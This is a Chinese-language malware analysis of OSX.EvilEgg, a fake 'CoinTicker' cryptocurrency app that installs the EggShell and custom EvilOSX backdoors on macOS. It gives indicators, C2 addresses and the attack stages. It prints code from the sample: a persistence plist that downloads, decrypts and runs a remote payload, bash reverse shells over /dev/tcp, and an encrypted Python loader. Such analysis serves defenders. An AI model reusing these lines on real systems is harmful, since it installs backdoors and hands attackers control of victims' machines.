# [事件] OSX.EvilEgg伪装CoinTicker行情应用投放EggShell与定制版EvilOSX（bot.py）后门案

> 注：本档案对应原条目 `EvilOSX远控衍生变种` 归档，严格依据给定权威信源 [The Mac Malware of 2018](https://objective-see.org/blog/blog_0x3C.html) 中 `OSX.EvilEgg`（投放定制 `EvilOSX` `bot.py` 与 `EggShell`）一节的真实披露内容重构；原信源未记载「伪装日常图像办公程序」或「循环弹 iCloud 密码框」情节，此处均按实证信源如实还原。

* **攻击类型**：macOS 假冒加密货币实用工具投毒与双后门投放（Fake Application Dropper / 仿冒域名诱导下载 + 双 LaunchAgent 持久化 + 反向 Shell 与定制版 Python RAT）
* **活跃时间与地区**：2018 年 9 月起在野活跃（Objective-See 于 2019 年 1 月 1 日发布 2018 年度 macOS 恶意软件全景分析报告收录，转引自 Malwarebytes 研究员 Thomas Reed 2018 年披露；分发域名 `coin-sticker.com` 于发现前数月新近注册） · 全球 macOS 加密货币交易者与持币用户
* **涉事软件与样本**：
  * **伪装应用名称**：`CoinTicker`（表面为面向加密货币投资者的行情追踪小工具）
  * **仿冒分发域名**：`coin-sticker[.]com`（仅在合法拼写上多出一个字母 `s` 的形近域名）
  * **恶意家族与投递载荷**：
    * 一级投放器：`OSX.EvilEgg`（亦称 `OSX.EvilShell`）
    * 二级开源后门组件一：`EggShell`（下载至 `/tmp/espl`）
    * 二级开源后门组件二：定制版 `EvilOSX`（源自 GitHub 用户 `Marten4n6` 开源项目的 `bot.py` 脚本）
  * **持久化 LaunchAgent 与落地路径**：
    * `~/Library/LaunchAgents/.espl.plist`（Label：`com.apple.espl`）
    * `~/Library/LaunchAgents/com.apple.EOFHXpQvqhr.plist`（用于保持定制 `EvilOSX` `bot.py` 持续运行）
    * `/tmp/.info.enc`、`/tmp/.info.py`、`/tmp/espl`、`/tmp/.server.sh`
  * **C2 与远程载荷地址**：
    * 载荷托管 GitHub 仓库：`https://github[.]com/youarenick/newProject/raw/master/info.enc`、`https://github[.]com/youarenick/newProject/raw/master/mac`（报告发布时已下线）
    * `EggShell` / 反向 Shell C2：`94[.]156[.]189[.]77`（端口 `2280`）
    * 定制 `EvilOSX`（`bot.py`）C2：`185[.]206[.]144[.]226`（端口 `1339`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：注册形近域名伪装加密货币行情工具引流

* **行为序列与强迫交互**：
  1. 攻击者在攻击发起前数月新近注册拼写高度迷惑的仿冒域名 `coin-sticker[.]com`（与加密货币行情常见名称 `CoinTicker` 仅差一个 `s` 字母）。
  2. 攻击者在该域名下包装上架看似正常实用的 macOS 加密货币实时价格追踪工具 **`CoinTicker`**，吸引关注币价行情的 Mac 用户访问下载。
* **真实诱骗原话 / 界面文案**：原文未披露 `coin-sticker.com` 网页页面上的具体英文宣传原话（仅指出该应用在表面上看似一款面向加密货币投资者的实用工具）。

#### 阶段 2：用户下载并手动运行假冒 CoinTicker 应用

* **行为序列与强迫交互**：
  1. 受害者从 `coin-sticker[.]com` 下载 `CoinTicker` 应用包并在 macOS 本机运行。
  2. 应用启动后一方面维持加密货币行情工具的外观掩护，另一方面在后台毫无提示地静默投放多组持久化启动项与加密载荷脚本。
* **真实诱骗原话 / 界面文案**：原文未披露 `CoinTicker` 启动后的界面弹窗或授权文案。

#### 阶段 3：写入伪装 `com.apple` 前缀 LaunchAgent 并解密投递双后门

* **行为序列与强迫交互**：
  1. `CoinTicker` 恶意应用运行后，首先在用户目录下释放持久化配置 `~/Library/LaunchAgents/.espl.plist`（伪装系统服务标签 `com.apple.espl`，配置 `RunAtLoad=true` 且 `StartInterval=90`）。
  2. 该 LaunchAgent 每 90 秒调用一次 `sh -c` 命令，通过 `curl -k -L` 从 `https://github.com/youarenick/newProject/raw/master/info.enc` 下载加密脚本至 `/tmp/.info.enc`，随即使用口令 `111111qq` 执行 `openssl enc -aes-256-cbc -d` 解密为 `/tmp/.info.py` 并调用 `python` 运行。
  3. `/tmp/.info.py` 立即启动指向 `94.156.189.77:2280` 的 `bash` 反向 Shell，从同仓库 `.../raw/master/mac` 下载开源 macOS 后门 **`EggShell`** 至 `/tmp/espl`，并创建执行 `/tmp/.server.sh` 维持反向 Shell 连接。
  4. 与此同时，恶意程序还会执行另一段内嵌 Python 解密启动代码：以当前用户名与主机硬件节点 ID 拼接十六进制字符串作为密钥（`getpass.getuser() + "-" + str(uuid.getnode())`），本地解密释放定制版 **`EvilOSX`** 后门（`bot.py`），并建立第二个伪装苹果官方命名的用户级 LaunchAgent **`com.apple.EOFHXpQvqhr.plist`** 确保持久常驻。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗界面或弹窗文字。

#### 阶段 4：建立双通道远控会话执行任意指令（指向加密资产窃取）

* **行为序列与强迫交互**：
  1. `EggShell` 与 `/tmp/.server.sh` 通过 `94.156.189.77:2280` 为攻击者提供交互式反向 Shell 通道。
  2. 定制化 `EvilOSX`（`bot.py`）同步回连 `185.206.144.226:1339` 接收远程控制指令。
  3. 结合双向反向 Shell 与两套独立 macOS 后门的协同控制，攻击者可完全接管受感染 Mac 并在主机上执行任意远程命令；Objective-See 指出鉴于其专门面向加密货币用户的初始投饵场景，攻击者的核心动机指向窃取受害者主机上的加密货币资产。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体施害方话术。

---

### 真实样本静态逆向与代码对抗特征

* **主持久化配置文件（`~/Library/LaunchAgents/.espl.plist`）**：
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
  <plist version="1.0">
  <dict>
          <key>AbandonProcessGroup</key>
          <true/>
          <key>Label</key>
          <string>com.apple.espl</string>
          <key>ProgramArguments</key>
          <array>
                  <string>sh</string>
                  <string>-c</string>
                  <string>nohup curl -k -L -o /tmp/.info.enc https://github.com/youarenick/newProject/raw/master/info.enc; openssl enc -aes-256-cbc -d -in /tmp/.info.enc -out /tmp/.info.py -k 111111qq; python /tmp/.info.py</string>
          </array>
          <key>RunAtLoad</key>
          <true/>
          <key>StartInterval</key>
          <integer>90</integer>
  </dict>
  </plist>
  ```
* **二级载荷 `/tmp/.info.py` 关键远控逻辑**：
  ```bash
  # 建立反向 Shell 至 94.156.189.77:2280
  nohup bash &> /dev/tcp/94.156.189.77/2280 0>&1

  # 下载 EggShell 后门至 /tmp/espl
  curl -k -L -o /tmp/espl https://github.com/youarenick/newProject/raw/master/mac
  ```
  同时生成并运行 `/tmp/.server.sh`：
  ```bash
  #! /bin/bash
  nohup bash &> /dev/tcp/94.156.189.77/2280 0>&1
  ```
* **绑定主机指纹密钥的定制 `EvilOSX`（`bot.py`）解密加载器**：
  恶意程序通过 `getpass.getuser()` 与 `uuid.getnode()` 动态派生 AES-256-CBC 解密密钥（仅能在目标宿主环境按相同用户名和 MAC 节点解码），提取出基于 GitHub 用户 `Marten4n6` 开源 `EvilOSX` 项目定制的 `bot.py`，回连 `185.206.144.226:1339`，并注册 `com.apple.EOFHXpQvqhr.plist` 持久化驻留：
  ```python
  #!/usr/bin/env python
  # -*- coding: utf-8 -*-
  import os
  import getpass
  import uuid

  def get_uid():
      return "".join(x.encode("hex") for x in (getpass.getuser() + "-" + str(uuid.getnode())))

  exec("".join(os.popen("echo 'U2FsdGVkX19GsbCj4lq2hzo27vqseHTtKbNTx9...TjO1GlH1+7cP7pDYa8ykBquk4WhU0/UqE' | openssl aes-256-cbc -A -d -a -k %s -md md5" % get_uid()).readlines()))
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Mac Malware of 2018: EvilOSX In-the-Wild Variants](https://objective-see.org/blog/blog_0x3C.html)
